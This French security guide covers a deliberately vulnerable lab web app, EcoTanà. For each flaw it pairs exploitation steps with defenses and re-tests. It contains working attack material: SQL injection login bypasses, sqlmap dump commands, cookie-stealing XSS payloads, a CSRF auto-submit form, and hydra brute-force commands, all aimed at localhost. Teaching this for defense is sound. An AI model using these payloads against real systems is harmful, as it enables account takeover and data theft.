# Sécurité — attaquer pour mieux défendre

Ce document décrit les vulnérabilités **intentionnelles** du mode `vulnerable`, leur exploitation, les défenses implémentées dans le mode `secure`, la correspondance OWASP Top 10 2021 et des scores CVSS **indicatifs**, ainsi que les procédures de re-test.

> Règle éthique : toutes les attaques visent uniquement EcoTanà, dans le laboratoire local fourni. Données simulées. Toute attaque vers un autre réseau, équipement ou compte réel entraîne la disqualification immédiate.

---

## 1. Activer les modes

```bash
# Mode vulnérable (cible d'attaque)
docker compose down -v
ECOTANA_MODE=vulnerable docker compose up --build      # http://localhost:5000

# Mode sécurisé (défense)
docker compose down -v
ECOTANA_MODE=secure docker compose up --build          # http://localhost:5000

# En local (venv)
ECOTANA_MODE=secure python run.py
```

Le badge en haut à droite indique le mode actif (`VULNÉRABLE` rouge / `SÉCURISÉ` vert). `GET /healthz` renvoie aussi `"mode"`.

---

## 2. Synthèse

| # | Faille | OWASP Top 10 (2021) | CVSS indicatif | Mode vulnérable | Mode sécurisé |
|---|---|---|---|---|---|
| 1 | Injection SQL | A03 — Injection | ~9.8 Critique | Concaténation dans login, recherche bacs, filtre missions API | Requêtes préparées + bcrypt + messages génériques |
| 2 | XSS stocké | A03 — Injection | ~7.3 Élevé | Description brute rendue via `\|safe`/`Markup` ; cookie sans HttpOnly | Échappement Jinja, `strip_tags`, CSP `script-src 'self'`, cookie HttpOnly |
| 3 | CSRF | A01 — Broken Access Control | ~6.5 Moyen | Aucun jeton sur les POST | Jeton de session sur tout POST + confirmation serveur + `SameSite=Lax` |
| 4 | Authentification faible | A07 — Identification and Authentication Failures | ~9.8 Critique | Mots de passe faibles, MD5, pas de verrouillage, messages distincts | bcrypt (coût 12), verrouillage 5 échecs/15 min, 10 tentatives/min/IP, politique 12+, 2FA TOTP |
| 5 | Contrôle d'accès cassé (IDOR) | A01 — Broken Access Control | ~6.5 Moyen | Tout agent voit toute fiche agent, toute tournée, peut tout modifier | Vérifications serveur self/admin/rôle sur fiches, tournées, agents, signalements |
| 6 | Mauvaise configuration | A05 — Security Misconfiguration | ~8.6 Élevé | `/debug`, `/backup/`, dump SQL (mots de passe, clés), aucun en-tête, secret faible | 404 + sauvegarde supprimée, en-têtes durcis, secret aléatoire, cookies durcis, conteneur non-root |

Défenses transverses complémentaires : journal d'audit (`/journal`, A09), séparation des rôles, validation des entrées numériques, `MAX_CONTENT_LENGTH` 2 Mo, session régénérée à la connexion, WAF optionnel (ModSecurity + OWASP CRS).

Les scores CVSS sont des **estimations indicatives** pour prioriser le rapport ; ils ne remplacent pas un calcul CVSS 3.1 complet avec vecteur.

---

## 3. Faille 1 — Injection SQL

### Où (mode vulnérable)

- `ecotana/auth.py`, fonction `login()` : deux requêtes concaténées :
  - `SELECT * FROM agents WHERE username = '<username>'`
  - `SELECT * FROM agents WHERE username = '<username>' AND password_plain = '<password>'`
- `ecotana/views.py`, fonction `bacs()` : recherche `q` concaténée dans `code LIKE`, `nom LIKE`, `quartier LIKE`.
- `ecotana/api.py`, fonction `api_missions()` : filtre `statut` concaténé.

### Exploitation

**Contournement de connexion** (le `--` doit être suivi d'un espace) :

```bash
curl -i -c /tmp/jar --data-urlencode "username=admin' -- " --data-urlencode "password=x" \
  http://localhost:5000/login
# 302 Location: /dashboard  -> session admin
curl -b /tmp/jar -o /dev/null -w "%{http_code}\n" http://localhost:5000/dashboard
# 200
```

Dans le navigateur : identifiant `admin' -- `, mot de passe quelconque.

**Énumération des utilisateurs** : `fantôme` → « Utilisateur inconnu. » ; `admin` + mauvais mot de passe → « Mot de passe incorrect. »

**Extraction avec sqlmap** (après connexion normale pour obtenir un cookie `session`) :

```bash
sqlmap -u "http://localhost:5000/bacs?q=test" --cookie="session=<COOKIE>" --batch --dbs
sqlmap -u "http://localhost:5000/bacs?q=test" --cookie="session=<COOKIE>" --batch -D <base> --dump
```

**API** :

```bash
curl -H "X-API-Key: ecotana-robot-key-2026" \
  "http://localhost:5000/api/v1/missions?statut=' OR '1'='1"
# retourne toutes les missions
```

### Défense (mode sécurisé)

- Toutes les requêtes utilisent des **paramètres liés** (`?`) : login, recherche bacs, filtre missions, CRUD.
- Mots de passe vérifiés avec **bcrypt** ; impossible de contourner par comparaison de chaîne.
- Message unique « Identifiants invalides. » (401) pour utilisateur inconnu ou mauvais mot de passe ; hash factice vérifié pour égaliser le temps.
- En production, prévoir un compte SQLite/PostgreSQL à privilèges limités (l'énoncé le mentionne).

### Re-test

| Requête | Vulnérable | Sécurisé |
|---|---|---|
| `POST /login` avec `admin' -- ` | `302 /dashboard` | `401` (ou `403` sans jeton CSRF) « Identifiants invalides » |
| `/dashboard` ensuite | `200` | redirection `/login` |
| `/bacs?q=' OR '1'='1` | requête modifiée | `LIKE` littéral, résultats normaux |
| `/api/v1/missions?statut=' OR '1'='1` | toutes les missions | `count: 0` |

---

## 4. Faille 2 — XSS stocké

### Où (mode vulnérable)

- `ecotana/views.py`, `signalements()` : la description est enregistrée brute.
- Templates `index.html` et `signalements.html` : `{{ s.description|rich }}` où le filtre `rich_text` (`ecotana/security.py`) renvoie du `Markup` non échappé en mode vulnérable.
- Cookie de session sans `HttpOnly` → un script peut lire `document.cookie` (vol de session).

### Exploitation

Se connecter (ex. `agent1 / 123456`), aller sur `/signalements`, créer un signalement avec :

```html
<script>alert(document.cookie)</script>
```

Puis ouvrir l'accueil `/` (ou `/signalements`) : le script s'exécute chez tous les visiteurs connectés ou non.

Autres charges utiles : `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`.

### Défense (mode sécurisé)

- **Échappement des sorties** : `rich_text()` renvoie `escape(value)` ; le filtre ne fait plus jamais confiance au contenu.
- **Nettoyage des champs** : `strip_tags()` (HTMLParser) retire les balises à l'entrée de `description` et `quartier` ; longueur limitée à 1000 caractères ; type whitelisté.
- **CSP** : `Content-Security-Policy: default-src 'self'; img-src 'self' data: https://*.tile.openstreetmap.org https://tile.openstreetmap.org; style-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self'` — aucun script inline, aucun CDN (Leaflet est servi localement depuis `static/vendor/leaflet/` ; seules les tuiles OpenStreetMap sont autorisées en `img-src`).
- **Cookie** : `HttpOnly` + `SameSite=Lax` (+ `Secure` si HTTPS) : `document.cookie` ne voit plus la session.
- Aucun `style="..."` ni gestionnaire d'événement inline dans les templates (compatibilité CSP).

### Re-test

| Étapes | Vulnérable | Sécurisé |
|---|---|---|
| Créer le signalement avec `<script>…` | enregistré tel quel | balises retirées (`alert(...)` en texte) |
| `GET /` | `<script>alert(document.cookie)</script>` dans le HTML | `&lt;script&gt;`/texte, aucun `<script>` de l'attaquant |
| En-tête CSP | absent | `script-src 'self'` présent |
| Cookie de session | sans HttpOnly | `HttpOnly; SameSite=Lax` |

---

## 5. Faille 3 — CSRF

### Où (mode vulnérable)

Routes mutantes sans jeton : `POST /tournees/<id>/supprimer`, `/valider`, `/mission`, `/bacs/<id>/niveau`, `/signalements`, `/signalements/<id>/statut`, `/agents/...`, `/profil/mot-de-passe`, `/logout`. Aucune vérification `Origin`/`Referer` ni `SameSite`.

### Exploitation

Page piégée (à héberger localement, ex. `http://localhost:8000/csrf.html`) :

```html
<form action="http://localhost:5000/tournees/1/supprimer" method="post" id="f"></form>
<script>document.getElementById('f').submit()</script>
```

Un agent ou admin connecté qui ouvre cette page supprime la tournée 1 à son insu. Même principe pour valider une tournée, modifier un niveau de bac, changer un statut de signalement, etc.

Équivalent `curl` avec le cookie de session :

```bash
curl -X POST -b /tmp/jar http://localhost:5000/tournees/1/supprimer -o /dev/null -w "%{http_code}\n"
# 302 et la tournée disparaît (6 -> 5)
```

### Défense (mode sécurisé)

- **Jeton anti-CSRF en session** (`_csrf`, `secrets.token_urlsafe(32)`), injecté dans chaque formulaire (`csrf_token()`) et vérifié centralement par `verify_csrf()` dans `before_request` pour toute méthode `POST/PUT/PATCH/DELETE` hors API. Échec → `403 « Jeton CSRF invalide ou absent. »`.
- **`SameSite=Lax`** sur le cookie de session.
- **Confirmation serveur** pour les suppressions (`tournee_supprimer`, `agent_supprimer` exigent `confirmation=oui`).
- **Rotation** du jeton et de la session à la connexion (`_finish_login` → `session.clear()`).
- La **connexion** elle-même est protégée par CSRF (empêche le login CSRF).

### Re-test

| Requête | Vulnérable | Sécurisé |
|---|---|---|
| `POST /tournees/1/supprimer` sans jeton | `302`, tournée supprimée | `403` |
| avec `csrf_token` mais sans `confirmation=oui` | — | `302` retour fiche, tournée conservée |
| avec jeton + `confirmation=oui` | — | `302`, tournée supprimée |

---

## 6. Faille 4 — Authentification faible

### Où (mode vulnérable)

- Mots de passe de démo faibles (`admin123`, `123456`, `azerty`, `password`, `0000`), affichés sur la page de connexion.
- Stockage en clair (`password_plain`) + MD5 non salé (`password_hash`).
- Aucune limitation des tentatives, aucun verrouillage.
- Messages distincts : « Utilisateur inconnu. » vs « Mot de passe incorrect. »
- Aucune politique de mot de passe ; pas de 2FA.

### Exploitation

**Force brute** sur le formulaire :

```bash
for p in 123456 azerty password 0000 admin123; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    --data-urlencode "username=agent1" --data-urlencode "password=$p" \
    http://localhost:5000/login)
  echo "$code $p"
done
```

**Avec hydra** (exemple) :

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt localhost http-post-form \
  "/login:username=^USER^&password=^PASS^:Mot de passe incorrect"
```

**Lecture des mots de passe** : `/backup/ecotana_backup.sql` contient les `INSERT INTO agents` avec `password_plain` (voir faille 6).

### Défense (mode sécurisé)

- **bcrypt** (coût 12 par défaut, `ECOTANA_BCRYPT_ROUNDS`) ; `password_plain` est mis à `NULL` par `sync_security_mode()`.
- **Message générique** « Identifiants invalides. » (401) ; hash factice pour un utilisateur inexistant (réduction de l'écart de temps).
- **Verrouillage de compte** : 5 échecs → `locked_until` = +15 min (`agents.failed_attempts`, `locked_until`) ; pendant le verrouillage : `429 « Compte temporairement verrouillé… »`.
- **Limitation par IP** : 10 tentatives/min → `429 « Trop de tentatives… »` (compteur en mémoire `rate_limited`).
- **Politique de mot de passe** : 12 caractères min., minuscule, majuscule, chiffre, caractère spécial (création/modification d'agent, changement de mot de passe).
- **Double authentification TOTP** activable par l'utilisateur dans `/profil` (secret généré, confirmation par code, désactivation avec mot de passe) ; étape `/login/2fa` après le mot de passe.
- **Session** : `session.clear()` à la connexion, cookie `HttpOnly`, `SameSite=Lax`, `Secure` si HTTPS.
- **Journalisation** : `auth.failure`, `auth.locked`, `auth.rate_limit`, `auth.2fa_failure`, `auth.login`.

### Re-test

| Test | Vulnérable | Sécurisé |
|---|---|---|
| Utilisateur inconnu vs mauvais mot de passe | messages différents | même message, même code `401` |
| 5 mauvais mots de passe puis bon mot de passe | connexion normale | `429` verrouillé |
| Plus de 10 tentatives/min depuis la même IP | aucune limite | `429` |
| Stockage en base | clair + MD5 32 hex | `password_plain` NULL, hash `$2b$…` |
| Mot de passe faible à la création | accepté | refusé avec liste des critères |

---

## 7. Faille 5 — Contrôle d'accès cassé (IDOR)

### Où (mode vulnérable)

- `GET /agents/<id>` : `agent_detail()` n'exige que d'être connecté → `agent1` lit la fiche de `admin` (`/agents/1`) : email, téléphone, rôle, tournées.
- `GET /agents` : tout agent voit l'annuaire complet.
- Tournées : `GET /tournees`, `/tournees/<id>`, validation, suppression, génération de mission accessibles à tout agent, quelle que soit la propriété.
- `POST /signalements/<id>/statut` : tout agent peut modifier n'importe quel signalement.

### Exploitation

Connecté en `agent1` (`id=3`) :

```bash
curl -b /tmp/agent1_jar http://localhost:5000/agents/1 | grep admin@ecotana.mg
curl -b /tmp/agent1_jar -X POST http://localhost:5000/tournees/1/supprimer -o /dev/null -w "%{http_code}\n"
```

### Défense (mode sécurisé)

- `agent_detail()` : accès autorisé si `g.user["id"] == agent_id` ou rôle `admin`, sinon `403` + journal `access.denied`.
- `agents()` (annuaire) : admin uniquement.
- Tournées : `_peut_gerer_tournee()` — admin/responsable, ou agent propriétaire (`tournee.agent_id == g.user["id"]`) ; la liste des tournées d'un agent est filtrée sur ses propres tournées ; `tournee_detail`, `valider`, `supprimer`, `mission` renvoient `403` sinon.
- `signalement_statut()` : admin/responsable uniquement.
- `agent_nouveau/modifier/supprimer` : `admin_required` ; suppression de son propre compte interdite.
- Création de tournée par un agent : il ne peut s'affecter qu'à lui-même.

### Re-test

| Test (connecté `agent1`, id 3) | Vulnérable | Sécurisé |
|---|---|---|
| `GET /agents/1` | `200` (email admin visible) | `403` |
| `GET /agents/3` | `200` | `200` |
| Liste `/tournees` | toutes les tournées | seulement celles d'agent1 |
| `POST /tournees/1/supprimer` (tournée d'agent1 ? admin ?) | accepté selon session | `403` si non propriétaire et non admin/responsable |

---

## 8. Faille 6 — Mauvaise configuration

### Où (mode vulnérable)

- `GET /debug` (`views.debug()`) : affiche toute la configuration Flask (`SECRET_KEY` faible par défaut `ecotana-secret-faible`, `API_KEY`, `DB_PATH`, options) et les variables d'environnement.
- `GET /backup/` : index du répertoire de sauvegardes ; `GET /backup/ecotana_backup.sql` : dump SQL complet (agents avec mots de passe en clair, bacs, tournées, missions) + commentaires `-- SECRET_KEY:` et `-- API_KEY:`.
- Aucun en-tête de sécurité (pas de CSP, nosniff, X-Frame-Options, Referrer-Policy, Permissions-Policy, HSTS).
- Cookies sans `HttpOnly` ni `SameSite` ; `SESSION_COOKIE_SECURE` désactivé.
- `SECRET_KEY` par défaut connu → falsification de cookie de session possible.
- HTTP en clair ; pas de TLS.

### Exploitation

```bash
curl -s http://localhost:5000/debug | grep -iE "api_key|secret_key"
curl -s http://localhost:5000/backup/ecotana_backup.sql | grep "INSERT INTO agents" | head -2
curl -sI http://localhost:5000/login | grep -ci "content-security-policy"   # 0
```

Combinaison avec les autres failles : la clé API volée permet de créer/lire des missions ; le secret de session permet de forger un cookie admin ; les mots de passe en clair alimentent la force brute.

### Défense (mode sécurisé)

- `/debug` et `/backup/` (y compris tout fichier) renvoient `404` ; `remove_backup()` supprime les fichiers de `BACKUP_DIR` au démarrage.
- **En-têtes** ajoutés par `secure_headers()` : `Content-Security-Policy`, `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`, `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy: camera=(), microphone=(), geolocation=()`, `Strict-Transport-Security` si HTTPS.
- **Secret** : aléatoire 256 bits généré au démarrage si `SECRET_KEY` est vide en mode sécurisé.
- **Cookies** : `HttpOnly`, `SameSite=Lax`, `Secure` si `ECOTANA_HTTPS=1`.
- **HTTPS** : `ECOTANA_HTTPS=1` + mode sécurisé → TLS auto-signé (Flask `adhoc`, `cryptography`).
- **Conteneur** : utilisateur non-root `ecotana`, volume `/data` dédié, healthcheck.
- **Erreurs** : page générique `erreur.html`, pas de trace d'exécution ; les exceptions non gérées sont journalisées côté serveur.
- **WAF optionnel** : `docker-compose.waf.yml` place OWASP ModSecurity CRS devant l'application (port 8080) pour bloquer SQLi/XSS génériques et scanner les requêtes (à valider dans votre environnement).

### Re-test

| Test | Vulnérable | Sécurisé |
|---|---|---|
| `GET /debug` | `200` (clés exposées) | `404` |
| `GET /backup/` | `200` listing | `404` |
| `GET /backup/ecotana_backup.sql` | `200` dump | `404` |
| En-tête CSP | absent | présent (`script-src 'self'`) |
| Cookie après login | sans HttpOnly | `HttpOnly; SameSite=Lax` |

---

## 9. Journalisation et audit (A09)

Table `journal` (`ecotana/security.py::log_action`), consultable dans `/journal` (admin, 200 derniers événements) :

- `auth.login`, `auth.logout`, `auth.failure`, `auth.locked`, `auth.rate_limit`, `auth.2fa_failure`, `auth.2fa_enabled`, `auth.2fa_disabled`, `auth.password_change`
- `access.denied` (IDOR bloqué)
- `api.unauthorized` (clé invalide), `api.mission.create`, `api.mission.statut`
- `tournee.create/validate/delete`, `mission.create`, `signalement.create/statut`, `bac.niveau`, `agent.create/update/delete`

Limite : pas d'alerting temps réel ni d'envoi vers un SIEM (perspective).

---

## 10. Correspondance OWASP Top 10 2021

| Catégorie OWASP | Couverte par |
|---|---|
| A01 Broken Access Control | CSRF (3), IDOR/contrôles de rôles (5) |
| A02 Cryptographic Failures | Mots de passe MD5/clair vs bcrypt (4), HTTP vs HTTPS (6) |
| A03 Injection | SQLi (1), XSS stocké (2) |
| A04 Insecure Design | Modes labo/secure, confirmations d'actions sensibles |
| A05 Security Misconfiguration | `/debug`, `/backup`, en-têtes, cookies, secret (6) |
| A06 Vulnerable and Outdated Components | Dépendances minimales (`requirements.txt`), à maintenir à jour |
| A07 Identification & Authentication Failures | Authentification faible (4), 2FA, verrouillage |
| A08 Software and Data Integrity Failures | Contrôle des rôles admin sur les écritures sensibles |
| A09 Security Logging & Monitoring Failures | Journal d'audit (9) |
| A10 Server-Side Request Forgery | Non applicable (aucune requête sortante côté serveur) |

---

## 11. Checklist de re-test (après durcissement)

1. `pytest tests/ -q` → 21 passed.
2. `curl /healthz` → `"mode":"secure"`.
3. SQLi login (`admin' -- `) → refus ; `/dashboard` inaccessible.
4. `GET /bacs?q=' OR '1'='1` → liste normale, pas d'erreur SQL.
5. XSS : signalement `<script>…` → neutralisé, CSP présente, cookie HttpOnly.
6. CSRF : `POST /tournees/1/supprimer` sans jeton → 403.
7. Auth : 5 échecs → 429 verrouillé ; message unique inconnu/mauvais mot de passe ; hash `$2b$`.
8. IDOR : `agent1` sur `/agents/1` → 403.
9. `/debug`, `/backup/`, `/backup/ecotana_backup.sql` → 404.
10. En-têtes : CSP, nosniff, X-Frame-Options, Referrer-Policy, Permissions-Policy.
11. API : sans clé → 401 ; `?statut=' OR '1'='1` → count 0.
12. Journal : événements visibles dans `/journal` (admin).
13. 2FA : activer dans `/profil`, se reconnecter → étape code TOTP.

---

## 12. Limites connues du mode sécurisé

- Serveur de développement Flask (pas de Gunicorn/reverse proxy fourni) ; à remplacer en production.
- Limitation de débit en mémoire (réinitialisée au redémarrage, non partagée entre instances).
- SQLite : pas de compte applicatif à privilèges restreints distinct ; prévoir PostgreSQL + rôle dédié en production.
- HTTPS désactivé par défaut ; `ECOTANA_HTTPS=1` fournit un certificat auto-signé de démonstration.
- 2FA optionnelle par utilisateur (non imposée globalement).
- La création de mission via API ne valide pas finement chaque champ des points (voir `docs/API.md` §5).
- Le WAF (`docker-compose.waf.yml`) est fourni en option et doit être testé dans votre environnement.
- Le secret de session généré aléatoirement en sécurisé (si `SECRET_KEY` vide) change à chaque redémarrage : les sessions sont invalidées, comportement attendu.
- La carte interactive charge les tuiles OpenStreetMap depuis Internet (domaine autorisé dans `img-src`) ; hors-ligne, un schéma SVG de secours s'affiche automatiquement (voir `docs/ARCHITECTURE.md` §8).
